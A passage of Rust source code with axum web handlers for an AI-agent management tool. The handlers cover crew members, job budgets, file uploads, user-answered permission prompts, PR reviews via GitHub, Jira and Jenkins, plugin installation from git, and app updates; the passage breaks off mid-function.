async fn crew_complete(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<CompleteBody>) -> Res<Json<Value>> {
    let c = crew::get(&web.app, &id).ok_or_else(|| missing("crew member"))?;
    let app = web.app.clone();
    let items = tokio::task::spawn_blocking(move || crate::complete::suggest(&app, &c.cwd, &b.token)).await.map_err(bad)?;
    Ok(Json(json!({ "items": items })))
}

/// Largest file the web app may attach (pasted, dropped or picked).
const UPLOAD_MAX: usize = 50 * 1024 * 1024;

/// A file attached in the web app: the body is the file, `X-File-Name` its
/// name (URL-encoded). Answers the saved file's path, which goes in the message.
async fn upload(State(web): State<Web>, headers: HeaderMap, body: axum::body::Bytes) -> Res<Json<Value>> {
    let name = headers.get("x-file-name").and_then(|v| v.to_str().ok()).map(crate::uploads::percent_decode).unwrap_or_default();
    if body.is_empty() {
        return Err(bad("the file is empty"));
    }
    let path = crate::uploads::save(&web.app.data, &name, &body).map_err(bad)?;
    Ok(Json(json!({ "path": path })))
}

#[derive(Deserialize)]
struct FileBody {
    name: String,
}

/// An attached file, for the message's thumbnail or chip: only from the
/// uploads folder, by its name there.
async fn upload_file(State(web): State<Web>, Json(b): Json<FileBody>) -> Res<Response> {
    if b.name.is_empty() || crate::uploads::clean_name(&b.name) != b.name {
        return Err(bad("not an uploaded file"));
    }
    let path = crate::uploads::dir(&web.app.data).join(&b.name);
    let bytes = tokio::fs::read(&path).await.map_err(|_| (StatusCode::NOT_FOUND, "no such file".to_string()))?;
    let mime = mime_guess::from_path(&path).first_or_octet_stream();
    // Shown inline only when it is an image; anything else downloads.
    let image = crate::uploads::is_image(&path);
    let disposition = if image { "inline".to_string() } else { format!("attachment; filename=\"{}\"", b.name) };
    let ctype = if image { mime.essence_str().to_string() } else { "application/octet-stream".into() };
    Ok(([(header::CONTENT_TYPE, ctype), (header::CONTENT_DISPOSITION, disposition)], bytes).into_response())
}

#[derive(Deserialize)]
struct PermBody {
    request_id: String,
    decision: String,
    message: Option<String>,
    input: Option<Value>,
}

async fn perm(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<PermBody>) -> Res<StatusCode> {
    if !matches!(b.decision.as_str(), "allow" | "always" | "deny") {
        return Err(bad("decision must be allow, always or deny"));
    }
    chat::answer(&web.app, &id, &b.request_id, &b.decision, b.message.filter(|m| !m.trim().is_empty()), b.input)
        .map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

async fn action(State(web): State<Web>, Path((id, action)): Path<(String, String)>) -> Res<StatusCode> {
    let app = &web.app;
    let w = app.get(&id).ok_or_else(|| missing("workspace"))?;
    match action.as_str() {
        "interrupt" => ops::interrupt(app, &w.id),
        "stop" => ops::stop(app, &w.id),
        "clear" => ops::clear(app, &w.id),
        "seen" => ops::seen(app, &w.id),
        "keep" => ops::keep(app, &w.id),
        "archive" => ops::archive(app, &w.id, true),
        "trust" => ops::trust(app, &w.id, true),
        "untrust" => ops::trust(app, &w.id, false),
        "phone" => ops::to_phone(app, &w.id).await.map_err(bad)?,
        "chat" => ops::to_chat(app, &w.id).map_err(bad)?,
        "unarchive" => ops::archive(app, &w.id, false),
        "start" if w.kind == Kind::Terminal => {
            let (a, w2) = (app.clone(), w.clone());
            tokio::task::spawn_blocking(move || term::start(&a, &w2)).await.map_err(bad)?.map_err(bad)?;
        }
        _ => return Err(bad(format!("unknown action {action}"))),
    }
    Ok(StatusCode::NO_CONTENT)
}

async fn sched_save(State(web): State<Web>, Json(s): Json<Schedule>) -> Res<Json<Schedule>> {
    Ok(Json(ops::save_schedule(&web.app, s).map_err(bad)?))
}

async fn sched_delete(State(web): State<Web>, Path(id): Path<String>) -> StatusCode {
    ops::delete_schedule(&web.app, &id);
    StatusCode::NO_CONTENT
}

/// Looks at a chat's watched pages at the next tick.
async fn watch_now(State(web): State<Web>, Path(id): Path<String>) -> Json<Value> {
    crate::pagewatch::check_now(&web.app, &id);
    Json(Value::Null)
}

/// Reconnect Teams: a new Teams tab in the extension.
async fn browser_reset(State(web): State<Web>) -> Res<Json<Value>> {
    crate::browser::reset_teams(&web.app).await.map_err(bad)?;
    Ok(Json(Value::Null))
}

/// Settings → Extension folder: where awak keeps the extension.
async fn extension_folder(State(web): State<Web>) -> Res<Json<Value>> {
    let d = crate::ext::dir(&web.app).map_err(bad)?;
    Ok(Json(json!({"dir": d.display().to_string(), "version": crate::ext::bundled()})))
}

/// Settings → Sync now: this awak's extension written to its folder.
async fn extension_sync(State(web): State<Web>) -> Res<Json<Value>> {
    let (d, v) = crate::ext::sync_now(&web.app).map_err(bad)?;
    Ok(Json(json!({"dir": d.display().to_string(), "version": v})))
}

/// Settings → Back up now: a backup on the machine awak runs on.
async fn backup_now(State(web): State<Web>) -> Res<Json<Value>> {
    let app = web.app.clone();
    let f = tokio::task::spawn_blocking(move || crate::backup::make(&app, &crate::backup::folder(&app, None))).await.map_err(bad)?.map_err(bad)?;
    Ok(Json(json!(f.display().to_string())))
}

/// Whether Slack and Teams are signed in in the background browser.
async fn browser_connections(State(web): State<Web>) -> Json<Value> {
    if !web.app.settings().background_browser {
        return Json(json!({"off": true}));
    }
    let list = crate::browser::connections(&web.app).await;
    Json(json!(list.into_iter().map(|(name, ok, why)| json!({"name": name, "ok": ok, "why": why})).collect::<Vec<_>>()))
}

async fn settings(State(web): State<Web>, Json(mut s): Json<Settings>) -> Res<Json<Settings>> {
    ops::normalize_settings(&web.app, &mut s).map_err(bad)?;
    let before = web.app.settings();
    web.app.save_settings(s.clone());
    // Another release channel: the release seen on the old one goes.
    if before.update_channel != s.update_channel {
        set_web_update(|u| u.latest = None);
    }
    // A new extension folder: written at once.
    if let Some(Err(e)) = crate::ext::settings_saved(&web.app, &before) {
        return Err(bad(e));
    }
    // More room may let queued jobs start.
    crew::dispatch(&web.app);
    Ok(Json(s))
}

#[derive(Deserialize)]
struct DirQ {
    path: Option<String>,
}

async fn dirs(Query(q): Query<DirQ>) -> Res<Json<Value>> {
    let (path, parent, dirs) = ops::list_dirs(q.path.as_deref().unwrap_or("~")).map_err(bad)?;
    let git = FsPath::new(&path).join(".git").exists();
    Ok(Json(json!({"path": path, "parent": parent, "dirs": dirs, "git": git})))
}

#[derive(Deserialize)]
struct HireBody {
    #[serde(default)]
    brief: String,
    #[serde(default)]
    name: String,
    #[serde(default)]
    gender: Gender,
    #[serde(default)]
    preset: String,
    #[serde(default)]
    traits: Traits,
    cwd: String,
    model: Option<String>,
    permission_mode: Option<String>,
    #[serde(default)]
    account: Option<String>,
    #[serde(default)]
    look: u32,
}

async fn hire(State(web): State<Web>, Json(b): Json<HireBody>) -> Res<Json<Value>> {
    let name = if b.name.trim().is_empty() {
        let taken: Vec<String> = web.app.crews.lock().unwrap().iter().map(|c| c.name.clone()).collect();
        crew::random_name(b.gender, &taken)
    } else {
        b.name
    };
    let h = Hire {
        brief: b.brief,
        name,
        gender: b.gender,
        preset: if b.preset.is_empty() { "Balanced".into() } else { b.preset },
        traits: b.traits,
        cwd: b.cwd,
        model: b.model.filter(|m| !m.trim().is_empty()),
        permission_mode: b.permission_mode.filter(|m| !m.is_empty()),
        account: b.account.filter(|a| !a.is_empty()),
        look: b.look,
    };
    let c = crew::hire(&web.app, h).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(c).unwrap_or_default()))
}

#[derive(Deserialize)]
struct Brief {
    brief: String,
}

async fn suggest(State(web): State<Web>, Json(b): Json<Brief>) -> Json<Value> {
    let s = crew::suggest(&web.app, &b.brief).await;
    Json(serde_json::to_value(s).unwrap_or_default())
}

fn svg(body: String) -> Response {
    ([(header::CONTENT_TYPE, "image/svg+xml")], body).into_response()
}

/// A crew member's portrait. Not secret (a drawing from their name), so a
/// GET is fine even where a CDN caches it.
async fn avatar(State(web): State<Web>, Path(id): Path<String>) -> Res<Response> {
    // The inbox's Concierge.
    if id == "concierge" {
        return Ok(svg(crate::avatar::concierge_svg()));
    }
    let c = crew::get(&web.app, &id).ok_or_else(|| missing("crew member"))?;
    Ok(svg(c.avatar()))
}

#[derive(Deserialize)]
struct Preview {
    #[serde(default)]
    name: String,
    #[serde(default)]
    gender: Gender,
    #[serde(default)]
    look: u32,
}

/// The face a crew member would get, for the hire form.
async fn avatar_preview(Query(p): Query<Preview>) -> Response {
    svg(crate::avatar::svg(&p.name, p.gender, p.look))
}

#[derive(Deserialize)]
struct Folder {
    cwd: String,
}

async fn crew_folder(State(web): State<Web>, Path(id): Path<String>, Json(f): Json<Folder>) -> Res<Json<Value>> {
    let c = crew::set_folder(&web.app, &id, &f.cwd).map_err(bad)?;
    Ok(Json(serde_json::to_value(c).unwrap_or_default()))
}

#[derive(Deserialize)]
struct CrewAccount {
    /// An account id, "auto", or empty/none: Settings.
    account: Option<String>,
}

async fn crew_account(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<CrewAccount>) -> Res<Json<Value>> {
    let c = crew::set_account(&web.app, &id, b.account).map_err(bad)?;
    Ok(Json(serde_json::to_value(c).unwrap_or_default()))
}

#[derive(Deserialize)]
struct CrewWorktree {
    /// A worktree per job or not; none: Settings.
    worktree: Option<bool>,
}

async fn crew_worktree(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<CrewWorktree>) -> Res<Json<Value>> {
    let c = crew::set_worktree(&web.app, &id, b.worktree).map_err(bad)?;
    Ok(Json(serde_json::to_value(c).unwrap_or_default()))
}

#[derive(Deserialize)]
struct CrewBudgets {
    /// As typed ("$5", "2M"); empty: none.
    #[serde(default)]
    job: String,
    #[serde(default)]
    day: String,
}

/// A crew member's budgets: per job and per day.
async fn crew_budget(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<CrewBudgets>) -> Res<Json<Value>> {
    let rate = crate::budget::rate(&web.app);
    let (job, day) = (crate::budget::parse(&b.job, rate).map_err(bad)?, crate::budget::parse(&b.day, rate).map_err(bad)?);
    let c = crew::set_budgets(&web.app, &id, job, day).map_err(bad)?;
    Ok(Json(serde_json::to_value(c).unwrap_or_default()))
}

#[derive(Deserialize)]
struct BudgetAct {
    /// "raise", "once" or "stop".
    act: String,
    /// For "raise": by how much, as typed ("$2", "1M"); empty: the pause's step.
    #[serde(default)]
    by: String,
}

fn budget_act(app: &Shared, b: &BudgetAct, step: f64) -> anyhow::Result<crate::budget::Act> {
    Ok(match b.act.as_str() {
        "raise" => crate::budget::Act::Raise(crate::budget::parse(&b.by, crate::budget::rate(app)).map_err(|e| anyhow::anyhow!(e))?.unwrap_or(step)),
        "once" => crate::budget::Act::Once,
        "stop" => crate::budget::Act::Stop,
        a => anyhow::bail!("unknown budget action {a}"),
    })
}

/// Raise, go on once or stop a chat paused at its budget.
async fn ws_budget(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<BudgetAct>) -> Res<StatusCode> {
    let w = web.app.get(&id).ok_or_else(|| bad("no such chat"))?;
    let job = w.job.as_deref().and_then(|j| crew::find_job(&web.app, j)).and_then(|j| j.paused);
    let step = w.budget_pause.or(job).map(|p| p.step()).unwrap_or(0.0);
    let act = budget_act(&web.app, &b, step).map_err(bad)?;
    crate::budget::act(&web.app, &id, act).await.map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

/// The same for a job paused at its budget.
async fn job_budget(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<BudgetAct>) -> Res<StatusCode> {
    let j = crew::find_job(&web.app, &id).ok_or_else(|| bad("no such job"))?;
    let step = j.paused.clone().or_else(|| j.worker.as_deref().and_then(|w| web.app.get(w)).and_then(|w| w.budget_pause)).map(|p| p.step()).unwrap_or(0.0);
    // A job not paused: its own budget set (`by` as the new budget).
    if step == 0.0 && b.act == "set" {
        let v = crate::budget::parse(&b.by, crate::budget::rate(&web.app)).map_err(bad)?;
        crew::set_job_budget(&web.app, &id, v).map_err(bad)?;
        return Ok(StatusCode::NO_CONTENT);
    }
    let act = budget_act(&web.app, &b, step).map_err(bad)?;
    crate::budget::act_job(&web.app, &j.id, act).await.map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

async fn new_look(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    let c = crew::new_look(&web.app, &id).map_err(bad)?;
    Ok(Json(serde_json::to_value(c).unwrap_or_default()))
}

#[derive(Deserialize)]
struct CharacterAsk {
    ask: String,
}

/// A change to a crew member's character, asked in words: Claude's
/// proposal (not saved).
async fn character_suggest(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<CharacterAsk>) -> Res<Json<Value>> {
    let ch = crew::suggest_character(&web.app, &id, &b.ask).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(ch).unwrap_or_default()))
}

async fn character_set(State(web): State<Web>, Path(id): Path<String>, Json(ch): Json<crew::Character>) -> Res<Json<Value>> {
    let c = crew::set_character(&web.app, &id, &ch).map_err(bad)?;
    Ok(Json(serde_json::to_value(c).unwrap_or_default()))
}

async fn random_name(State(web): State<Web>, Json(p): Json<Preview>) -> Json<Value> {
    let taken: Vec<String> = web.app.crews.lock().unwrap().iter().map(|c| c.name.clone()).collect();
    Json(json!({"name": crew::random_name(p.gender, &taken)}))
}

async fn memory(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    let c = crew::get(&web.app, &id).ok_or_else(|| missing("crew member"))?;
    let text = crew::memory_view(&web.app, &c.id);
    Ok(Json(json!({"text": text})))
}

#[derive(Deserialize)]
struct JobBody {
    title: String,
    #[serde(default)]
    prompt: String,
    /// An account id or "auto"; none or empty: the crew member's.
    #[serde(default)]
    account: Option<String>,
    /// Pin it to the sidebar from the start.
    #[serde(default)]
    pinned: bool,
    /// Jira project for its ticket; "" none; absent: the setting.
    #[serde(default)]
    jira: Option<String>,
    /// Its own branch and worktree or not; absent: the crew member's choice.
    #[serde(default)]
    worktree: Option<bool>,
    /// Its own effort; empty: the setting for jobs.
    #[serde(default)]
    effort: Option<String>,
    /// Its budget as typed ("$5", "2M"); empty: the crew member's per job.
    #[serde(default)]
    budget: String,
}

async fn job_add(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<JobBody>) -> Res<Json<Value>> {
    if b.title.trim().is_empty() {
        return Err(bad("a job needs a title"));
    }
    let budget = crate::budget::parse(&b.budget, crate::budget::rate(&web.app)).map_err(bad)?;
    let mut j = crew::add_job_with(&web.app, &id, &b.title, &b.prompt, crew::JobExtra { account: b.account, jira: b.jira, budget, worktree: b.worktree, effort: b.effort, ..Default::default() }).map_err(bad)?;
    if b.pinned {
        crew::set_pinned(&web.app, &j.id, true).map_err(bad)?;
        j.pinned = true;
    }
    Ok(Json(serde_json::to_value(j).unwrap_or_default()))
}

#[derive(Deserialize)]
struct ReviewBody {
    url: String,
    /// Where the result is posted too (Slack, Teams).
    #[serde(default)]
    reply_to: Option<String>,
}

/// A new review (or back to a PR's review chat): its workspace.
async fn review_open(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    let w = crate::review::open(&web.app, &b.url, b.reply_to).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(w).unwrap_or_default()))
}

async fn review_again(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    let w = crate::review::again(&web.app, &b.url).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(w).unwrap_or_default()))
}

/// A pull request beside a chat: its details and checks, and its files
/// with their patches (from GitHub, with the user's token).
async fn pull_request(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    let (repo, n) = crate::review::parse_pr(&b.url).ok_or_else(|| bad("not a GitHub pull request link"))?;
    let pr = crate::prs::pr(&web.app, &repo, n).await.map_err(|e| bad(format!("{e:#}")))?;
    let files = crate::prs::files(&web.app, &repo, n).await.map_err(|e| bad(format!("{e:#}")))?;
    Ok(Json(json!({"pr": pr, "files": files})))
}

/// A GitHub issue beside a chat: its facts, body, newest comments and the
/// pull requests that mention it.
async fn github_issue(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    let Some(crate::items::Item::Issue { repo, number }) = crate::items::Item::parse(&b.url, &[]) else { return Err(bad("not a GitHub issue link")) };
    let i = crate::items::issue(&web.app, &repo, number).await.map_err(|e| bad(format!("{e:#}")))?;
    Ok(Json(json!({"issue": i})))
}

/// A Jira ticket beside a chat (with the JIRA_* credentials), or why not
/// ({fail}: no credentials, another site, Jira's error), for the panel to say.
async fn jira_ticket(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    let Some(crate::items::Item::Ticket { site, key }) = crate::items::Item::parse(&b.url, &[b.url.split("/browse/").next().unwrap_or("").to_string()]) else { return Err(bad("not a Jira ticket link")) };
    Ok(Json(match crate::jira::ticket(&web.app, &site, &key).await {
        Ok(t) => json!({"ticket": t}),
        Err(f) => json!({"fail": f, "message": f.to_string()}),
    }))
}

#[derive(Deserialize)]
struct JenkinsLink {
    url: String,
    #[serde(default)]
    more: bool,
    #[serde(default)]
    size: u64,
}

impl JenkinsLink {
    fn item(&self) -> Res<(String, Option<u64>)> {
        // The page decided it is Jenkins' (its own list of known ones).
        let root = self.url.split("/job/").next().unwrap_or("").to_string();
        match crate::items::Item::parse(&self.url, &[root]) {
            Some(crate::items::Item::Jenkins { job, number }) => Ok((job, number)),
            _ => Err(bad("not a Jenkins link")),
        }
    }
}

/// A Jenkins run or job beside a chat, or why it cannot be read.
async fn jenkins_page(State(web): State<Web>, Json(b): Json<JenkinsLink>) -> Res<Json<Value>> {
    let (job, number) = b.item()?;
    Ok(Json(match crate::jenkins_page::read(&web.app, &job, number, b.more, b.size).await {
        Ok(p) => json!({"page": p}),
        Err(m) => json!({"miss": m}),
    }))
}

async fn jenkins_stop(State(web): State<Web>, Json(b): Json<JenkinsLink>) -> Res<Json<Value>> {
    let (job, Some(n)) = b.item()? else { return Err(bad("not a Jenkins run")) };
    crate::jenkins_page::stop(&web.app, &job, n).await.map_err(|m| bad(m.message))?;
    Ok(Json(Value::Null))
}

/// Settings → Jira → Test: who the JIRA_* credentials sign in as (read again).
async fn jira_test(State(web): State<Web>) -> Json<Value> {
    let r = crate::jira::myself(&web.app).await;
    let env = crate::jira::env_cached().map(|e| e.1).unwrap_or_default();
    Json(match r {
        Ok(m) => json!({"ok": m, "jira": env}),
        Err(e) => json!({"error": e, "jira": env}),
    })
}

async fn review_ok(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    let w = crate::review::ok_to_approve(&web.app, &b.url).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(w).unwrap_or_default()))
}

async fn review_skip(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    crate::review::skip_approval(&web.app, &b.url).map_err(bad)?;
    Ok(Json(Value::Null))
}

/// Settings → Reviews → Test connection (the settings as saved).
async fn jenkins_test(State(web): State<Web>) -> Json<Value> {
    let r = crate::review_run::test(&web.app).await;
    let env = crate::jenkins::env_status();
    Json(match r {
        Ok(m) => json!({"ok": m, "jenkins": env}),
        Err(e) => json!({"error": e, "jenkins": env}),
    })
}

async fn review_local(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    crate::review_run::local(&web.app, &b.url).await.map_err(bad)?;
    Ok(Json(Value::Null))
}

async fn review_jenkins(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    crate::review_run::retry(&web.app, &b.url).map_err(bad)?;
    Ok(Json(Value::Null))
}

async fn review_pause(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    crate::review::pause(&web.app, &b.url).map_err(bad)?;
    Ok(Json(Value::Null))
}

async fn review_resume(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    crate::review::resume(&web.app, &b.url).await.map_err(bad)?;
    Ok(Json(Value::Null))
}

async fn review_stop(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    crate::review::stop(&web.app, &b.url).map_err(bad)?;
    Ok(Json(Value::Null))
}

async fn review_dismiss(State(web): State<Web>, Json(b): Json<ReviewBody>) -> Res<Json<Value>> {
    crate::review::dismiss(&web.app, &b.url).map_err(bad)?;
    Ok(Json(Value::Null))
}

#[derive(Deserialize)]
struct ReplySend {
    text: Option<String>,
}

/// A job request answered by the user instead (no job).
async fn reply_answer(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<ReplySend>) -> Res<Json<Value>> {
    let r = crate::replies::answer_instead(&web.app, &id, b.text.as_deref().unwrap_or("")).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(r).unwrap_or_default()))
}

/// An auto reply approved (with the user's edits): the inbox chat posts it.
async fn reply_send(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<ReplySend>) -> Res<Json<Value>> {
    let r = crate::replies::approve(&web.app, &id, b.text).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(r).unwrap_or_default()))
}

#[derive(Deserialize)]
struct ReplyJob {
    crew: String,
    title: Option<String>,
    prompt: Option<String>,
}

/// A job request approved: the job is made for that crew member.
async fn reply_job(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<ReplyJob>) -> Res<Json<Value>> {
    let r = crate::replies::make_job(&web.app, &id, &b.crew, b.title, b.prompt).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(r).unwrap_or_default()))
}

/// Existing jobs and chats a job request can go to (related ones first).
async fn reply_targets(State(web): State<Web>, Path(id): Path<String>) -> Res<Json<Value>> {
    let r = crate::replies::load(&web.app).into_iter().find(|r| r.id == id).ok_or_else(|| bad("no such reply"))?;
    Ok(Json(serde_json::to_value(crate::replies::targets(&web.app, &r)).unwrap_or_default()))
}

#[derive(Deserialize)]
struct SendTo {
    workspace: String,
}

/// A job request handed to an existing job's chat.
async fn reply_send_to(State(web): State<Web>, Path(id): Path<String>, Json(b): Json<SendTo>) -> Res<Json<Value>> {
    let r = crate::replies::send_to(&web.app, &id, &b.workspace).await.map_err(bad)?;
    Ok(Json(serde_json::to_value(r).unwrap_or_default()))
}

/// What a Remote Control chat's Claude asks permission for in its terminal.
async fn ws_asking(Path(id): Path<String>) -> Json<Value> {
    Json(json!({"text": crate::term::asking(&id)}))
}

#[derive(Deserialize)]
struct Permission {
    allow: bool,
}

/// Allow or Deny that permission (keys in its terminal).
async fn ws_permission(Path(id): Path<String>, Json(b): Json<Permission>) -> Res<Json<Value>> {
    tokio::task::spawn_blocking(move || crate::term::answer_permission(&id, b.allow)).await.map_err(bad)?.map_err(bad)?;
    Ok(Json(Value::Null))
}

/// Tokens used (at API prices, to compare) and what awak saved: all time,
/// or the local days `from` to `to` ("2026-12-01", both included; an end
/// left out is open).
async fn usage(State(web): State<Web>, body: Option<Json<Value>>) -> Json<Value> {
    let b = body.map(|Json(v)| v).unwrap_or_default();
    let day = |k: &str| b[k].as_str().and_then(|d| chrono::NaiveDate::parse_from_str(d.trim(), "%Y-%m-%d").ok()).map(|d| d.to_string());
    let range = match (day("from"), day("to")) {
        (None, None) => None,
        (f, t) => Some((f.unwrap_or_else(|| "0000-01-01".into()), t.unwrap_or_else(|| "9999-12-31".into()))),
    };
    let mut r = crate::savings::report_in(&web.app, range);
    r["budgets"] = crate::budget::report(&web.app);
    r["forecasts"] = crate::budget::forecasts(&web.app);
    Json(r)
}

/// A plugin's page: its blocks (plugins::page).
async fn plugin_page(State(web): State<Web>, Path((name, page)): Path<(String, String)>) -> Res<Json<Value>> {
    Ok(Json(crate::plugins::page(&web.app, &name, &page).await.map_err(bad)?))
}

/// A button or form on a plugin's page: {toast, refresh, open}.
async fn plugin_action(State(web): State<Web>, Path(name): Path<String>, Json(call): Json<Value>) -> Res<Json<Value>> {
    Ok(Json(crate::plugins::action(&web.app, &name, call).await.map_err(bad)?))
}

#[derive(Deserialize)]
struct PluginValues {
    values: std::collections::HashMap<String, String>,
}

async fn plugin_settings(State(web): State<Web>, Path(name): Path<String>, Json(b): Json<PluginValues>) -> Res<StatusCode> {
    crate::plugins::save_settings(&web.app, &name, b.values).map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

async fn plugin_restart(State(web): State<Web>, Path(name): Path<String>) -> Res<StatusCode> {
    crate::plugins::restart(&web.app, &name).await.map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

async fn plugin_remove(State(web): State<Web>, Path(name): Path<String>) -> Res<StatusCode> {
    crate::plugins::remove(&web.app, &name).map_err(bad)?;
    Ok(StatusCode::NO_CONTENT)
}

#[derive(Deserialize)]
struct PluginMove {
    up: bool,
}

/// Up or down in the plugins' order (the sidebar's and Settings').
async fn plugin_move(State(web): State<Web>, Path(name): Path<String>, Json(b): Json<PluginMove>) -> Json<Settings> {
    let names: Vec<String> = crate::plugins::views(&web.app).into_iter().map(|p| p.name).collect();
    let mut s = web.app.settings();
    s.plugin_order = s.plugin_moved(&names, &name, b.up);
    web.app.save_settings(s.clone());
    Json(s)
}

#[derive(Deserialize)]
struct PluginInstall {
    /// A plugin's folder, or its Rust project (built first).
    folder: String,
    #[serde(default)]
    link: bool,
}

async fn plugin_install(State(web): State<Web>, Json(b): Json<PluginInstall>) -> Res<Json<Value>> {
    let folder = ops::expand(b.folder.trim());
    if folder.is_empty() {
        return Err(bad("the folder of a plugin (or its Rust project)"));
    }
    let data = web.app.data.clone();
    let (name, dest) = tokio::task::spawn_blocking(move || crate::plugins::install(&data, FsPath::new(&folder), b.link)).await.map_err(bad)?.map_err(bad)?;
    crate::plugins::start(&web.app, &dest).await.map_err(bad)?;
    Ok(Json(json!({"name": name})))
}

#[derive(Deserialize)]
struct GitFind {
    url: String,
    #[serde(rename = "ref", default)]
    git_ref: String,
}

/// The plugin folders in a git repo at a ref (plugin_git::find).
async fn plugin_git_find(State(web): State<Web>, Json(b): Json<GitFind>) -> Res<Json<crate::plugin_git::Listing>> {
    let data = web.app.data.clone();
    let l = tokio::task::spawn_blocking(move || crate::plugin_git::find(&data, &b.url, &b.git_ref)).await.map_err(bad)?.map_err(bad)?;
    Ok(Json(l))
}

#[derive(Deserialize)]
struct GitInstall {
    url: String,
    #[serde(rename = "ref", default)]
    git_ref: String,
    /// Folders in the repo.
    #[serde(default)]
    paths: Vec<String>,
    #[serde(default = "yes")]
    auto_update: bool,
}

fn yes() -> bool {
    true
}

/// Installs plugin folders from a git repo and starts them.
async fn plugin_git_install(State(web): State<Web>, Json(b): Json<GitInstall>) -> Res<Json<Value>> {
    let names = crate::plugin_git::install_and_start(&web.app, b.url, b.git_ref, b.paths, b.auto_update).await.map_err(bad)?;
    Ok(Json(json!({"names": names})))
}

#[derive(Deserialize)]
struct PluginUpdate {
    #[serde(default)]
    force: bool,
}

/// Reload from repo: fetch and reinstall (with `force`, even at the same commit).
async fn plugin_update(State(web): State<Web>, Path(name): Path<String>, Json(b): Json<PluginUpdate>) -> Res<Json<crate::plugin_git::Outcome>> {
    if crate::plugin_git::load(&crate::plugins::dir(&web.app.data).join(&name)).is_none() {
        return Err(bad(format!("{name} was not installed from git")));
    }
    let o = crate::plugin_git::update(&web.app, vec![name], b.force).await.pop().unwrap_or_default();
    Ok(Json(o))
}

#[derive(Deserialize)]
struct PluginSource {
    #[serde(rename = "ref")]
    git_ref: Option<String>,
    auto_update: Option<bool>,
}

/// A git plugin's ref (switch branch, pin a commit) or auto update.
async fn plugin_source(State(web): State<Web>, Path(name): Path<String>, Json(b): Json<PluginSource>) -> Res<Json<crate::plugin_git::Outcome>> {
    Ok(Json(crate::plugin_git::change(&web.app, &name, b.git_ref, b.auto_update).await.map_err(bad)?))
}

async fn plugins_reload(State(web): State<Web>) -> StatusCode {
    crate::plugins::start_all(web.app.clone()).await;
    StatusCode::NO_CONTENT
}

/// The web app's update: the newest release seen, one installing (its
/// progress is update::progress) or installed, and why one failed.
#[derive(Default, Clone, serde::Serialize)]
struct WebUpdate {
    latest: Option<String>,
    /// The release channel the check read ("stable" or "beta").
    channel: String,
    installing: Option<String>,
    ready: Option<String>,
    error: Option<String>,
}

static WEB_UPDATE: std::sync::Mutex<Option<WebUpdate>> = std::sync::Mutex::new(None);

fn web_update() -> WebUpdate {
    WEB_UPDATE.lock().unwrap().clone().unwrap_or_default()
}

fn set_web_update(f: impl FnOnce(&mut WebUpdate)) {
    f(WEB_UPDATE.lock().unwrap().get_or_insert_with(WebUpdate::default));
}

fn update_json(app: &Shared) -> Value {
    let busy = app.list().iter().filter(|w| matches!(w.status, crate::app::Status::Working | crate::app::Status::Waiting)).count();
    let whats_new = crate::update::whats_new_now().map(|(version, notes)| json!({"version": version, "notes": notes}));
    json!({"current": crate::update::CURRENT, "state": web_update(), "progress": crate::update::progress(), "busy": busy, "whats_new": whats_new})
}

/// What the server runs and the newest release (`check`: look again now).
async fn update_status(State(web): State<Web>, Json(b): Json<Value>) -> Json<Value> {
    let beta = crate::update::beta_channel(&web.app.settings());
    set_web_update(|u| u.channel = if beta { "beta" } else { "stable" }.into());
    if b["check"] == true && web_update().installing.is_none() {
        match crate::update::check(beta).await {
            Ok(l) => set_web_update(|u| {
                u.latest = l.map(|l| l.version);
                u.error = None;
            }),
            Err(e) => set_web_update(|u| u.error = Some(e.to_string())),
        }
    }
    Json(update_json(&web.app))
}

/// Installs the newest release in the background; its progress comes with
/// the status.
async fn update_install(State(web): State<Web>) -> Res<Json<Value>> {
    if web_update().installing.is_some() {
        return Ok(Json(update_json(&web.app)));
    }
    let beta = crate::update::beta_channel(&web.app.settings());
    let latest = crate::update::check(beta).await.map_err(bad)?.ok_or_else(|| bad("this is the newest version"))?;
    set_web_update(|u| {
        u.installing = Some(latest.version.clone());
        u.error = None;
    });
    tokio::spawn(async move {
        let r = crate::update::install(&latest, beta).await;
        set_web_update(|u| {
            u.installing = None;
            match r {
                Ok(i) => u.ready = Some(i.version),
                Err(e) => u.error = Some(e.to_string()),
            }
        });
    });
